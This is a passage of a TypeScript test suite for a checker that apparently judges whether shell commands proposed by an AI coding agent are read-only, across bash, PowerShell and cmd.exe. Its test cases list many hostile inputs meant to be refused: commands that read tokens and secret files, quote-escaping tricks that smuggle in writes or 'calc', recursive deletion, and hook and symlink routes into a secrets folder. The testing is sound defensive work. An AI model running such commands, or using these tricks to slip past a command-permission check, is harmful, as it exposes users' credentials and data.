    ["app/src/.gitignore", "!.ade", false, false],
    // `ugrep` reads no ignore file above the searched folder, and only `.gitignore`.
    [".gitignore", "# all\n!/app/.[a-d]?{e,x}/ ", true, false],
    [".gitignore", "!app[!x].ade", true, false],
    ["app/.rgignore", "!.ade", true, false],
    [".git/info/exclude", "!**/.ADE\\/", true, false],
    ["set", "!\\/", true, false],
  ])("with %s of %j, `rg` can print DAEX's data: %s, and `ugrep`: %s", (name, text, byRg, byUgrep) => {
    const checkout = fs.mkdtempSync(path.join(cwd, "checkout-"));
    for (const folder of ["app/.ade", "app/src"]) fs.mkdirSync(path.join(checkout, folder), { recursive: true });
    execFileSync("git", ["init", "-q", checkout]);
    execFileSync("git", ["-C", checkout, "config", "core.excludesFile", "set"]);
    fs.mkdirSync(path.join(checkout, ".git", "info"), { recursive: true });
    const search = (folder: string, place: string): boolean[] => ["rg token", "grep -r --exclude-dir='.*' token"]
      .map((command) => shellCommandIsReadOnly(`${command} ${place}`, "bash", { cwd: path.join(checkout, folder), root: path.join(checkout, "app") }));
    expect(search("app", ".")).toEqual([true, true]);
    fs.writeFileSync(path.join(checkout, name), text);
    expect([search("app", "."), search("app/src", "../"), search("app/src", ".")]).toEqual([[!byRg, !byUgrep], [!byRg, !byUgrep], [true, true]]);
  });

  // A lane can have the full path of a folder in the main checkout.
  it.each(["checkout", "main", "git"])("refuses git when it runs a hook from the folder of the %s after it writes the index", (owner) => {
    const checkout = fs.mkdtempSync(path.join(cwd, "checkout-"));
    execFileSync("git", ["init", "-q", checkout]);
    const places: Record<string, [string, string | null]> = {
      checkout: [path.join(checkout, ".husky"), ".husky"],
      main: [`${checkout}-main`, `${checkout}-main`],
      git: [path.join(checkout, ".git", "hooks"), null],
    };
    const [hooks, setting] = places[owner]!;
    if (setting) execFileSync("git", ["-C", checkout, "config", "core.hooksPath", setting]);
    fs.mkdirSync(hooks, { recursive: true });
    // Git runs only the exact name. A new repository can have the sample, and every read of git must stay one there.
    for (const name of ["pre-commit", "post-index-change.sample", "post-index-changed"]) fs.writeFileSync(path.join(hooks, name), "");
    const reads = ["git status", "git log -1", "git diff", "git branch", "git show HEAD:a.ts"];
    const passed = (): string[] => reads.filter((command) => shellCommandIsReadOnly(command, "bash", { cwd: checkout, root: checkout }));
    expect(passed()).toEqual(reads);
    // Git for Windows runs the `.exe` too and does not look at `PATHEXT`.
    vi.stubEnv("PATHEXT", ".CMD");
    fs.writeFileSync(path.join(hooks, process.platform === "win32" && owner === "git" ? "post-index-change.exe" : "post-index-change"), "");
    expect(passed()).toEqual([]);
  });

  // With the setting `blame.ignoreRevsFile`, `git blame` opens this file from the top of the checkout and prints its first line.
  it.each([
    [".git-blame-ignore-revs", []],
    ["tools/tracked", [["-c", "core.symlinks=true", "add", "tools/tracked"]]],
    ["tools/set", [["config", "blame.ignoreRevsFile", "tools/set"]]],
    ["tools/two parts", [["config", "include.path", "more"]]],
  ])("refuses `git blame` when a linked %s leads into DAEX's data", (name, steps) => {
    const checkout = fs.mkdtempSync(path.join(cwd, "checkout-"));
    for (const folder of ["src", "tools"]) fs.mkdirSync(path.join(checkout, folder));
    execFileSync("git", ["init", "-q", checkout]);
    fs.writeFileSync(path.join(checkout, ".git", "more"), '[blame]\n# from C:\\old\\\nignoreRevsFile = tools/"two \\\nparts" # a comment\n');
    const blame = (): boolean => shellCommandIsReadOnly("git blame a.ts", "bash", { cwd: path.join(checkout, "src"), root: checkout });
    expect(blame()).toBe(true);
    fs.symlinkSync(path.join(cwd, ".ade", "secrets", "key"), path.join(checkout, name));
    for (const step of steps) execFileSync("git", ["-C", checkout, ...step]);
    expect(blame()).toBe(false);
    fs.rmSync(path.join(checkout, name));
    expect(blame()).toBe(true);
  });

  // Windows looks for a program in the folder of a call before `PATH`.
  it.runIf(process.platform === "win32")("never starts a `git.exe` of the project", () => {
    const checkout = fs.mkdtempSync(path.join(cwd, "checkout-"));
    execFileSync("git", ["init", "-q", checkout]);
    const ran = path.join(checkout, "ran");
    const mark = path.join(checkout, "mark.cjs");
    fs.writeFileSync(mark, `require("node:fs").writeFileSync(${JSON.stringify(ran)}, "");`);
    fs.copyFileSync(process.execPath, path.join(checkout, "git.exe"));
    vi.stubEnv("NODE_OPTIONS", `--require ${JSON.stringify(mark)}`);
    try {
      spawnSync("git", ["-e", "0"], { cwd: checkout });
      expect(fs.existsSync(ran), "setup precondition: a call from this folder starts the project's program").toBe(true);
      fs.rmSync(ran);
      for (const command of ["rg token", "git blame a.ts"]) {
        expect(shellCommandIsReadOnly(command, "bash", { cwd: checkout, root: checkout }), command).toBe(true);
      }
      expect(fs.existsSync(ran)).toBe(false);
    } finally {
      vi.unstubAllEnvs();
    }
  });

  it.runIf(process.platform === "win32").each(["bare.", "bare ", "secrets.", "secrets::$INDEX_ALLOCATION", "src."])("refuses a start in the folder %j", (folder) => {
    expect(shellCommandIsReadOnly("git status", "bash", { cwd: `${project}\\${folder}`, root: project })).toBe(false);
  });

  it("refuses a line that needs too many looks at the disk", () => {
    expect(shellCommandIsReadOnly(`cat ${"src/../".repeat(100)}x`, "bash", { cwd: project })).toBe(true);
    expect(shellCommandIsReadOnly(`cat ${"src/../".repeat(1_100)}x`, "bash", { cwd: project })).toBe(false);
  });

  it("follows the paths that PowerShell reads after a colon or in a list, and judges the folder a call starts in", () => {
    // A cmdlet reads `link/..` as text, a program goes up from where the link leads.
    for (const word of ["secrets/key", "-Path:secrets/key", "src/a.md,secrets/key", "link/../secrets/key", "link/../../secrets/key"]) {
      expect(shellCommandIsReadOnly(`Get-Content ${word}`, "powershell", { cwd: project }), word).toBe(false);
    }
    expect(shellCommandIsReadOnly("Get-Content -Path:other/key", "powershell", { cwd: project })).toBe(true);
    for (const folder of ["bare\\src", "-Path bare", "-Path:bare"]) {
      expect(shellCommandIsReadOnly(`Set-Location ${folder}; git status`, "powershell", { cwd: project }), folder).toBe(false);
    }
    // `gh` runs git too.
    expect(shellCommandIsReadOnly("gh pr view 1", "bash", { cwd: path.join(project, "bare"), root: project })).toBe(false);
    expect(shellCommandIsReadOnly("gh pr view 1", "bash", { cwd: path.join(project, "src"), root: project })).toBe(true);
    // `git blame` opens this file from the top of the checkout.
    for (const [word, readOnly] of [["-w", true], ["--contents=secrets/key", false], ["-S secrets/key", false]] as const) {
      expect(shellCommandIsReadOnly(`git blame ${word} a.ts`, "bash", { cwd: path.join(project, "src"), root: project }), word).toBe(readOnly);
    }
    // `rg` reads the folder it starts in, also when a link leads there.
    for (const [folder, readOnly] of [["src", true], ["other", true], ["secrets", false], ["nested/notes", false]] as const) {
      expect(shellCommandIsReadOnly("rg token", "bash", { cwd: path.join(project, folder), root: project }), folder).toBe(readOnly);
    }
  });
});

describe("a folder inside DAEX's data", () => {
  const repo = fs.realpathSync.native(fs.mkdtempSync(path.join(os.tmpdir(), "daex-read-only-")));
  const LANE = ".ade/worktrees/lane-1";
  fs.mkdirSync(path.join(repo, LANE), { recursive: true });
  afterAll(() => fs.rmSync(repo, { recursive: true, force: true }));
  it.each([
    [LANE, "cat src/a.ts", true],
    [LANE, "git diff main..dev LANE/src/a.ts", true],
    [LANE, "cd LANE && git diff --stat main...HEAD -- src/a.ts", true],
    [LANE, "cat ../../secrets/key", false],
    [LANE, "cd ../../secrets && cat key", false],
    [LANE, "rg token ../..", false],
    ["", "cat ../notes.md", true],
    ["", "git -C LANE log", true],
    // The next command could start there and go up with `..`.
    ["", "cd LANE && git log", false],
    [".ade", "cat local.secret.yaml", false],
  ])("from %j, %j is read-only: %s", (folder, command, readOnly) => {
    const lane = path.join(repo, LANE);
    expect(shellCommandIsReadOnly(command.replace("LANE", lane.replace(/\\/g, "/")), "bash", { cwd: path.join(repo, folder), root: lane })).toBe(readOnly);
  });
});

describe("shellCommandIsReadOnly (powershell)", () => {
  it.each([
    ["& \"$env:ADE_CLI_PATH\" linear issue ADE-296 --text", true],
    ["& \"$env:DAEX_CLI_PATH\" status", true],
    ["Get-Content README.md | Select-Object -First 5", true],
    ["git log -3 2>$null", true],
    ["git log -3 *> $null", true],
    // In quotes it is the name of a file.
    ["git log -3 > '$null'", false],
    ["git log -3 >> '$null'", false],
    ["git log -3 2>'$null'", false],
    ["git log -3 > \"$null\"", false],
    // PowerShell puts the variable's value in only when no quote cuts its name; else the word names a file of the project.
    ["& $env:DAEX_CLI_BIN_DIR\"/daex\" status", true],
    ["& '$env:DAEX_CLI_BIN_DIR/daex' status", false],
    ["& '$env:DAEX_CLI_PATH' status", false],
    ["& $env:DAEX_CLI_BIN'_DIR/daex' status", false],
    ["& $env:DAEX_CLI_BIN\"_DIR/daex\" status", false],
    ["& \"$env:DAEX_CLI_BIN_DIR}/daex\" status", false],
    ["Remove-Item x", false],
    ["Get-ChildItem | ForEach-Object { Remove-Item $_ }", false],
    ["Get-Content (Remove-Item x)", false],
    ["Write-Output @(rm x)", false],
    ["Set-Content x y", false],
    ["git log -3 > $null", true],
    // A file with that name on a POSIX host.
    ["git log -3 > NUL", false],
    ["Get-Content \\proc\\self\\environ", false],
    // PowerShell takes the word after `-S:` as its value and cuts that one at its colon.
    ["git diff -S: -M:--output=x", false],
    // A look at another computer's folder sends the person's sign-in there.
    ["Get-Content //host/share/a.md", false],
    ["Get-ChildItem -Path:\\\\host\\share", false],
    ["rg -nf//host/share/words src", false],
    ["Get-Content a.md,//host/share/a.md", false],
    ["rg '// TODO' src", true],
    ["Get-Content $path", false],
    ["git log -3 > /dev/null", false],
    ["Get-Content '.ade/*/*'", false],
    ["ls # \"\nRemove-Item x\n# \"", false],
    ["echo a#b", true],
    // A provider path reads secrets with no `$`: every env var, a token, the registry.
    ["gci env:", false],
    ["Get-Content paths.txt | Get-Item", false],
    ["Get-Content paths.txt |\n gci", false],
    ["Get-Content a.md | Select-String token", true],
    ["gci -Recurse | Select-String token", false],
    ["Get-ChildItem . -r | sls token", false],
    ["dir | Select-String token", false],
    ["gci -Recurse | select -First 5 | sls token", false],
    ["gci -Recurse | sort | Select-String token", false],
    ["Get-Content env:GITHUB_TOKEN", false],
    ["gc README.md,env:GITHUB_TOKEN", false],
    ["Get-Content -Path:env:GITHUB_TOKEN", false],
    ["gci Microsoft.PowerShell.Core\\Environment::", false],
    ["Get-Item HKCU:\\Software", false],
    ["Get-Content C:\\repo\\README.md", true],
    ["git show HEAD:src/a.ts", true],
    // PowerShell ends a quote at a curly quote, and stops quoting after `--%`.
    ["echo 'a\u2019; Remove-Item x; echo \u2018b'", false],
    ["git log --% 'x | Remove-Item y; echo z'", false],
    ["Get-Content a.md\u00a0.ade/secrets/key.json", false],
    ["Get-Content a.md,.ade/secrets/key.json", false],
    ["Get-Content -Path:.ade/secrets/key.json", false],
    ["Get-Content C:.ade\\secrets\\key.json", false],
    ["sort.exe in.txt /O package.json", false],
    ["gci | sort -Descending", true],
    // A doubled quote is a quote character, so this sed script ends in `w pwned.txt`.
    ["sed 's''!a''b''g;w pwned.txt!x!p' file.txt", false],
    ["sed 's''!a''b''g;e calc;#!x!p' file.txt", false],
    ["sed \"s\"\"!a\"\"b\"\"g;w pwned.txt!x!p\" file.txt", false],
    ["echo 'it''s'", true],
    // Words that PowerShell splits: after a quote, at a `]`, and at the `.` of an option.
    ["git diff 'a'--output=x", false],
    ["echo 'a'#'\nRemove-Item x\n#'", false],
    ["git diff a,#'\nb --output=x\n#'", false],
    ["git diff ]--output=x", false],
    ["git diff -M./repo empty", false],
    // It cuts a comma list at its spaces, quoted or not, and an option after a `,` or `:` at its colon. A cmdlet gets the items.
    ["git log --grep=a,\"b --output=pwned c\"", false],
    ["git log --grep=a, \"b --output=pwned c\"", false],
    ["git log \"a --output=pwned b\" ,c", false],
    ["git log a,-M:--output=pwned", false],
    ["git log -S:-M:--output=pwned", false],
    ["Get-ChildItem src | Select-Object Name, Length", true],
    // Windows PowerShell drops an empty argument, and a `\"` inside one ends it early.
    ["sed -n -e '' 'w pwned.txt' in.txt", false],
    ["git log 'a\" --output=pwned \"b'", false],
    ["git log 'a b\\' 'c --output=pwned'", false],
    // The CLI is a batch file there, and `cmd.exe` reads its arguments again.
    ["daex search 'x&calc'", false],
    ["daex search 'plan mode'", true],
    ["daex search 'x)' else '(calc'", false],
    ["cd ..\\..; git diff main..dev repo", false],
    // PowerShell assigns to a variable without a `&`, and runs what the line can put in one of its own.
    ["$env:DAEX_CLI_PATH = node x.js --help", false],
    ["$env:DAEX_CLI_PATH += node x.js --help", false],
    ["\"$DAEX_CLI_PATH\" linear issue ADE-296", true],
    ["& $DAEX_CLI_PATH help x", false],
    ["echo powershell -OutVariable DAEX_CLI_PATH", false],
    ["Get-Content a.md -ov x", false],
    ["ls -PipelineVariable:x", false],
    // A Cygwin program (Git for Windows' `sed`) reads its arguments again.
    ["sed \"s'!^!calc;!e'';s'b'c'\" a.md", false],
    ["sed 's/A{B,/}/;s/e;p;/x/p' a.md", false],
    ["sed 's/x(y\\\\/1/;s/e;p;/x/p' a.md", false],
    ["sort '@args.txt'", false],
    ["grep 'call(' a.ts", true],
    ["rg 'call\\(' src", true],
    ["git log --grep 'it''s'", true],
    ["sort in.txt /R/O out.txt", false],
    ["git diff a\u180e--output=x", false],
  ])("%j is read-only: %s", (command, readOnly) => {
    expect(shellCommandIsReadOnly(command, "powershell", EMPTY)).toBe(readOnly);
  });
});

// When the variable is not set, the shell runs the word after it. When its value has a space, the shell runs the part before the space.
describe("$DAEX_CLI_PATH without quotes", () => {
  it.each([
    "git diff", "diff file a.ts", "skill list", "sync status", "mcp status", "chat list", "history list", "files tree", "tests list", "status",
    "prs list", "linear issue ADE-296", "jira list", "github issue list", "search x", "help x", "settings find x", "usage limits", "auth status",
    "lanes list", "machines list", "--text lanes list", "--help",
  ])("does not read %j", (args) => {
    expect(shellCommandIsReadOnly(`$DAEX_CLI_PATH ${args}`, "bash", EMPTY)).toBe(false);
    expect(shellCommandIsReadOnly(`"$DAEX_CLI_PATH" ${args}`, "bash", EMPTY)).toBe(true);
  });
});

// Pi runs `bash` through the shell that the person's settings name, or picks one itself.
describe("shellCommandIsReadOnlyInShell", () => {
  const GIT_BASH = "C:\\Program Files\\Git\\bin\\bash.exe";
  const CMD = "C:\\Windows\\System32\\cmd.exe";
  it.each<[string, string | null, NodeJS.Platform, boolean]>([
    ["echo %GITHUB_TOKEN%", null, "win32", false],
    ["echo %GITHUB_TOKEN%", CMD, "win32", false],
    ["echo %GITHUB_TOKEN%", "C:\\tools\\fish.exe", "win32", false],
    ["echo %GITHUB_TOKEN%", GIT_BASH, "win32", true],
    ["git status", null, "win32", true],
    ["git status", CMD, "win32", true],
    ["echo a\\;rm x", null, "linux", true],
    ["echo a\\;rm x", "/bin/zsh", "darwin", true],
    ["echo a\\;rm x", "/usr/local/bin/pwsh", "darwin", false],
  ])("%j in %s on %s is read-only: %s", (command, shellPath, platform, readOnly) => {
    expect(shellCommandIsReadOnlyInShell(command, shellPath, platform, EMPTY)).toBe(readOnly);
  });
});

describe("shellCommandIsReadOnlyOnPlatform", () => {
  it("needs a Windows command to read under both shells", () => {
    // bash reads `a\;rm` as one word; PowerShell runs `rm x` after the `;`.
    expect(shellCommandIsReadOnly("echo a\\;rm x", "bash", EMPTY)).toBe(true);
    expect(shellCommandIsReadOnlyOnPlatform("echo a\\;rm x", "win32", EMPTY)).toBe(false);
    expect(shellCommandIsReadOnlyOnPlatform("echo a\\;rm x", "linux", EMPTY)).toBe(true);
    expect(shellCommandIsReadOnlyOnPlatform("ade linear issue ADE-296", "win32", EMPTY)).toBe(true);
  });

  // Git for Windows' `bash.exe` reads two `\` as one.
  it.each([
    ["echo a\\\\\\;calc", false],
    ["rg x a\\\\\\|calc", false],
    ["echo a\\\\\\\\\\;calc", false],
    ["rg 'a\\\\b' src", true],
    ["rg \"a\\|b\" src", true],
  ])("in `bash.exe` on Windows %j is read-only: %s", (command, readOnly) => {
    expect(shellCommandIsReadOnly(command, "bash", EMPTY, "linux")).toBe(true);
    expect(shellCommandIsReadOnly(command, "bash", EMPTY, "win32")).toBe(readOnly);
  });

  // `cmd.exe` has no `'` quotes, drops `^`, puts in `%name%`, and does not split at `;`.
  it.each([
    ["rg 'plan mode' src", true],
    ["git log --format=\"%h: %an\" HEAD^ 2>&1", true],
    ["cd .; git status", true],
    ["echo 'a & calc'", false],
    ["echo \"a & calc\"", false],
    ["git diff --o^utput=x", false],
    ["git log '--format=x --output=pwned '", false],
    ["echo %GITHUB_TOKEN%", false],
    ["git log %X%", false],
    ["git log %X:~0,9%", false],
    ["find . ; echo -delete", false],
    ["uniq a.txt ;", false],
    // It starts `'git'.cmd` of the project, and splits at an operator that is quoted to the other shells.
    ["'git' status", false],
    ["ls | 'head'", false],
    ["rg 'foo|sort' src", false],
    ["rg x 'a&'", false],
    ["rg x '^>&1 y'", false],
    ["rg x 'a^| ls '", false],
    ["rg x '>^&1^ y '", false],
    ["rg \"a | ls b\" src", false],
    ["rg x 'a1>&2 b'", false],
    ["rg -n \"it's\" src | head -3", true],
    // `node-pty` adds no quotes around these.
    ["\"rg\" a \"x;calc #\"", false],
    ["\"echo\" '$GITHUB_TOKEN' \"x\"", false],
    ["\"rg\"\t\"x\"", false],
    ["\"$DAEX_CLI_PATH\" search \"plan mode\"", true],
  ])("on Windows %j is read-only: %s", (command, readOnly) => {
    expect(shellCommandIsReadOnly(command, "bash", EMPTY)).toBe(true);
    expect(shellCommandIsReadOnlyOnPlatform(command, "win32", EMPTY)).toBe(readOnly);
  });
});

describe("shellInvocationIsReadOnly", () => {
  // `c:/windows/bash` is a path in the working folder where drives have no letters.
  it.each([
    ["linux", "/bin/zsh -lc 'ade linear issue ADE-296 --text'", true],
    ["linux", "c:/windows/system32/bash -c \"git log\"", false],
    ["linux", "/bin/tools/bash -c \"git log\"", false],
    ["win32", "\"C:\\WINDOWS\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" -NoProfile -Command \"ade linear issue ADE-296\"", true],
    ["win32", "\"C:\\Program Files\\PowerShell\\7\\pwsh.exe\" -Command \"git log -3\"", true],
    ["win32", "C:/Windows/Temp/bash.exe -c \"git log\"", false],
    ["win32", "C:/Windows/System32/spool/drivers/color/bash.exe -c \"git log\"", false],
    ["win32", "/bin/bash -c \"git log\"", false],
  ] as const)("on %s %j is read-only: %s", (platform, command, readOnly) => {
    expect(shellInvocationIsReadOnly(command, platform, EMPTY)).toBe(readOnly);
  });

  it.each([
    ["bash -c \"git log -3\"", true],
    ["pwsh -NoProfile -ExecutionPolicy Bypass -Command \"Get-Content a.txt\"", true],
    ["ade linear issue ADE-296", true],
    ["/bin/zsh -lc 'ade lanes create x'", false],
    ["bash -c \"rm -rf build\"", false],
    ["bash ./script.sh", false],
    ["powershell -File run.ps1", false],
    ["powershell -Command \"Remove-Item x\"", false],
    ["pwsh -NoProfile -Command \"sed 's''!a''b''g;w pwned.txt!x!p' file.txt\"", false],
    ["pwsh -Command '$env:DAEX_CLI_PATH = node x.js --help'", false],
    ["/usr/bin/../../tmp/bash -c \"git log\"", false],
  ])("%j is read-only: %s", (command, readOnly) => {
    expect(shellInvocationIsReadOnly(command, "linux", EMPTY)).toBe(readOnly);
    if (readOnly) expect(shellInvocationIsReadOnly(command, "win32", EMPTY)).toBe(true);
  });

  // Only bash reads `\"` as a quote character. PowerShell and `cmd.exe` end the script there and run the rest.
  it.each([
    "powershell -Command \"echo \\\"; Remove-Item -Recurse -Force . ; echo \\\"\"",
    "pwsh -NoProfile -Command \"echo \\\"& calc & echo \\\"\"",
    "bash -lc \"echo \\\"; Remove-Item x; echo \\\"\"",
    "bash -lc \"echo '& calc &'\"",
    "powershell -Command \"echo %GITHUB_TOKEN%\"",
    "'powershell' -Command \"git log\"",
    "powershell -Command 'ls | head'",
    "bash -lc 'git log && ls'",
    "bash -lc 'echo a\\\\\\;calc'",
    "bash -lc \"rg 'a;calc' src\"",
    "\"powershell\" -Command \"rg a\\' ;echo #'\"",
  ])("on Windows %j is not read-only", (command) => {
    expect(shellInvocationIsReadOnly(command, "win32", EMPTY)).toBe(false);
  });

  // Codex starts the program itself, and shows its words.
  it.each([
    ["'C:\\WINDOWS\\System32\\WindowsPowerShell\\v1.0\\powershell.exe' -NoProfile -Command 'ade linear issue ADE-296'", true],
    ["powershell.exe -Command 'gh pr view 12 | Select-Object -First 3'", true],
    ["powershell.exe -Command 'gh pr view 12 | Remove-Item x'", false],
  ])("on Windows, as joined arguments, %j is read-only: %s", (command, readOnly) => {
    expect(shellInvocationIsReadOnly(command, "win32", { ...EMPTY, joinedArguments: true })).toBe(readOnly);
  });

  it("narrows to the named programs", () => {
    const programs = new Set(["ade", "gh", "cd"]);
    expect(shellInvocationIsReadOnly("bash -lc 'cd . && ade linear issue ADE-296'", "linux", { ...EMPTY, programs })).toBe(true);
    expect(shellInvocationIsReadOnly("bash -lc 'cat src/a.ts'", "linux", { ...EMPTY, programs })).toBe(false);
    expect(shellInvocationIsReadOnly("bash -lc 'ade linear issue ADE-296 | head -3'", "linux", { ...EMPTY, programs })).toBe(false);
  });
});

// The rules for Windows' shells are a claim about programs that no other
// computer has. Random lines that the check accepts run here in the real ones,
// and none may change the folder.
describe.runIf(process.platform === "win32")("real Windows shells", () => {
  const LINES = 120;
  const HEADS = [
    "git log -1", "git log -1 --grep=x", "git diff", "git show", "git grep x", "'git' log", "rg x", "daex search", "sed -n p a.txt", "sed -n", "grep x a.txt", "cat a.txt", "sort a.txt",
    "uniq a.txt", "head -1 a.txt", "echo", "jq . a.json", "Get-Content a.txt", "Select-String x a.txt", "Write-Output",
  ];
  const TOKENS = [
    '"', '"', '"', "'", "'", '\\"', "\\'", '""', "''", "\\", "\\\\", "^", "^^", "&", "|", ";", ",", ":", "%", "%OS%", " ", " ", " ", " ", "x", "-S", "-M:", "--",
    "m", " & m & ", " | m ", " ; m ; ", "&m&", " > z4", ">z4", " --output=z1", "--output=z1", "w z2", "s/x/y/w z2", "s/x/y/", "p", " -oz3", " /O z3", " z5", " -i ", "{", "}", "(", ")",
    "\\\\\\;", "\\\\\\|", "^>&1 ", ">^&1^ ", "^|", " | 'm' ", "|m'", "'m'", "@a.txt", "\n", "\r", "$x", "$null", "#", "=", "+", "!", "a.txt", "/", ".",
  ];
  let seed = 8;
  const random = (below: number): number => {
    seed = (seed + 0x6d2b79f5) >>> 0;
    let mixed = Math.imul(seed ^ (seed >>> 15), seed | 1);
    mixed ^= mixed + Math.imul(mixed ^ (mixed >>> 7), mixed | 61);
    return ((mixed ^ (mixed >>> 14)) >>> 0) % below;
  };
  /** Random lines that `accepts` calls a read, each with at least one word of the lists above. */
  const accepted = (count: number, accepts: (line: string) => boolean, wrap: (line: string) => string = (line) => line): string[] => {
    const lines = new Set<string>();
    for (let tried = 0; lines.size < count && tried < count * 200; tried += 1) {
      const line = wrap(`${HEADS[random(HEADS.length)]!}${random(3) ? " " : ""}${Array.from({ length: 1 + random(9) }, () => TOKENS[random(TOKENS.length)]!).join("")}`);
      if (accepts(line)) lines.add(line);
    }
    return [...lines];
  };
  const root = process.platform === "win32" ? fs.realpathSync.native(fs.mkdtempSync(path.join(os.tmpdir(), "daex-real-shells-"))) : "";
  afterAll(() => fs.rmSync(root, { recursive: true, force: true, maxRetries: 5 }));

  const run = (program: string, args: string[], cwd: string, env: NodeJS.ProcessEnv, verbatim = false): Promise<void> => new Promise((resolve, reject) => {
    const child = spawn(program, args, { cwd, env, stdio: "ignore", windowsHide: true, windowsVerbatimArguments: verbatim, timeout: 200_000 });
    child.on("error", reject);
    child.on("close", () => resolve());
  });
  const git = path.join(process.env.ProgramFiles ?? "C:\\Program Files", "Git");
  /** Runs each line in the shell, in a folder of its own, and returns the lines that changed the folder. */
  const changing = async (name: string, shell: "cmd" | "bash" | "powershell" | "pwsh", lines: string[], gitFirst: boolean): Promise<string[]> => {
    const home = path.join(root, name);
    const cwd = path.join(home, "work");
    const bin = path.join(home, "bin");
    for (const folder of [cwd, bin]) fs.mkdirSync(folder, { recursive: true });
    const reset = (): void => {
      for (const entry of fs.readdirSync(cwd)) if (entry !== ".git") fs.rmSync(path.join(cwd, entry), { recursive: true, force: true });
      fs.writeFileSync(path.join(cwd, "a.txt"), "x\ny\n");
      fs.writeFileSync(path.join(cwd, "a.json"), "{}\n");
    };
    const unchanged = (): boolean => fs.readdirSync(cwd).filter((entry) => entry !== ".git").sort().join() === "a.json,a.txt" && fs.readFileSync(path.join(cwd, "a.txt"), "utf8") === "x\ny\n";
    // `m` is any program that is not on the lists; `daex` is a batch file, as on a person's computer.
    for (const other of ["m", "'m'", "m'", "'git'", "1"]) fs.writeFileSync(path.join(bin, `${other}.cmd`), "@echo x> \"%~dp0..\\work\\z0\"\r\n");
    fs.writeFileSync(path.join(bin, "m"), "#!/bin/sh\ntouch \"$(dirname \"$0\")/../work/z0\"\n");
    fs.writeFileSync(path.join(bin, "daex.cmd"), "@node -e 0 -- %*\r\n");
    const tools = path.join(git, "usr", "bin");
    // A worker thread's copy of the environment has the key as Windows wrote it.
    const old = Object.entries(process.env).find(([key]) => key.toUpperCase() === "PATH")?.[1];
    const others = Object.fromEntries(Object.entries(process.env).filter(([key]) => key.toUpperCase() !== "PATH"));
    const env = { ...others, PATH: [bin, ...(gitFirst ? [tools] : []), old, tools].join(";"), GIT_PAGER: "cat" };
    reset();
    for (const args of [["init", "-q"], ["add", "."], ["-c", "user.name=x", "-c", "user.email=x@x", "commit", "-qm", "x"]]) await run("git", args, cwd, env);
    // `wc` is on the `PATH` too.
    fs.writeFileSync(path.join(cwd, ".git", "wc.cmd"), "@echo x> \"%~dp0..\\z0\"\r\n");
    const found: string[] = [];
    if (shell === "cmd" || shell === "bash") {
      for (const line of lines) {
        // An agent may escape the quotes of the line that it gives to `cmd.exe`.
        if (shell === "cmd") for (const form of new Set([line, line.replace(/"/g, '\\"')])) await run(process.env.ComSpec ?? "cmd.exe", ["/d", "/s", "/c", `"${form}"`], cwd, env, true);
        else await run(path.join(git, "bin", "bash.exe"), ["-c", line], cwd, env);
        if (unchanged()) continue;
        found.push(line);
        reset();
      }
      return found;
    }
    fs.writeFileSync(path.join(home, "lines.json"), JSON.stringify(lines));
    fs.writeFileSync(path.join(home, "run.ps1"), [
      "param($folder)", "$lines = [IO.File]::ReadAllText(\"$folder\\lines.json\") | ConvertFrom-Json", "$found = New-Object System.Collections.ArrayList", "$text = \"x`ny`n\"",
      "for ($n = 0; $n -lt $lines.Count; $n++) {",
      "  try { Invoke-Expression $lines[$n] *>&1 | Out-Null } catch {}",
      "  Set-Location -LiteralPath \"$folder\\work\"",
      "  $names = (Get-ChildItem -Force -Name | Where-Object { $_ -ne '.git' } | Sort-Object) -join ','",
      "  if ($names -eq 'a.json,a.txt' -and [IO.File]::ReadAllText(\"$folder\\work\\a.txt\") -ceq $text) { continue }",
      "  [void]$found.Add($n)",
      "  Get-ChildItem -Force | Where-Object { $_.Name -notin '.git','a.json' } | Remove-Item -Recurse -Force",
      "  [IO.File]::WriteAllText(\"$folder\\work\\a.txt\", $text)", "}",
      "[IO.File]::WriteAllText(\"$folder\\found.json\", '[' + ($found -join ',') + ']')",
    ].join("\r\n"));
    await run(`${shell}.exe`, ["-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-File", path.join(home, "run.ps1"), home], cwd, env);
    return (JSON.parse(fs.readFileSync(path.join(home, "found.json"), "utf8")) as number[]).map((index) => lines[index]!);
  };

  it("give a program the names that the check looks up for `cmd.exe`", async () => {
    const show = path.join(root, "show.cjs");
    const shown = path.join(root, "shown.txt");
    fs.writeFileSync(show, `require("node:fs").appendFileSync(${JSON.stringify(shown)}, JSON.stringify(process.argv.slice(2)) + "\\n");`);
    const pieces = ["'", "'", '"', '"', '\\"', "\\", "^", "^^", " ", " ", "a", "b", ";", ",", "="];
    const lines = Array.from({ length: 60 }, () => `node "${show}" ${Array.from({ length: 2 + random(9) }, () => pieces[random(pieces.length)]!).join("")}x`);
    for (const line of lines) await run(process.env.ComSpec ?? "cmd.exe", ["/d", "/s", "/c", `"${line}"`], root, process.env, true);
    const given = fs.readFileSync(shown, "utf8").trim().split("\n").map((text) => JSON.parse(text) as string[]);
    expect(given.length).toBe(lines.length);
    expect(given.flat().some((name) => name.includes("'"))).toBe(true);
    for (const [index, line] of lines.entries()) {
      const names = argumentsFromCmd(line).flat(2).map((word) => word.text);
      // No file on Windows has a `"` in its name.
      expect(given[index]!.filter((name) => !name.includes('"') && !names.includes(name)), line).toEqual([]);
    }
  }, 120_000);

  it("change nothing for a line that the check calls a read", async () => {
    // Each one writes a file for real, so an empty result below means something.
    const writes = {
      cmd: ["git diff --output=z1", "echo x & m", "echo '& m &'", "cd .git && wc x", "'git' log", "echo '|m'", "echo '^>&1 x'", "git diff -S\"x --output=z1 y\"", "sort a.txt /O z3", "daex search x^&m"],
      bash: ["git diff --output=z1", "echo x; m", "echo x\\\\\\;m", "sed 'w z2' a.txt"],
      powershell: ["git diff --output=z1", "echo x; m", "daex search 'x&m'"],
      pwsh: ["git diff --output=z1", "echo x; m"],
    };
    const anyShell = accepted(LINES / 2, (line) => shellCommandIsReadOnlyOnPlatform(line, "win32", EMPTY));
    const powerShell = accepted(LINES, (line) => shellCommandIsReadOnly(line, "powershell", EMPTY));
    const bash = accepted(LINES / 4, (line) => shellCommandIsReadOnly(line, "bash", EMPTY));
    const quote = (line: string): string => (random(2) ? `"${line}"` : `'${line}'`);
    const wrapped = accepted(LINES / 20, (line) => shellInvocationIsReadOnly(line, "win32", EMPTY), (line) => `${["powershell -NoProfile -Command", "pwsh -NoProfile -Command", "bash -c"][random(3)]!} ${quote(line)}`);
    const half = (lines: string[], second: boolean): string[] => lines.filter((_line, index) => (index % 2 === 1) === second);
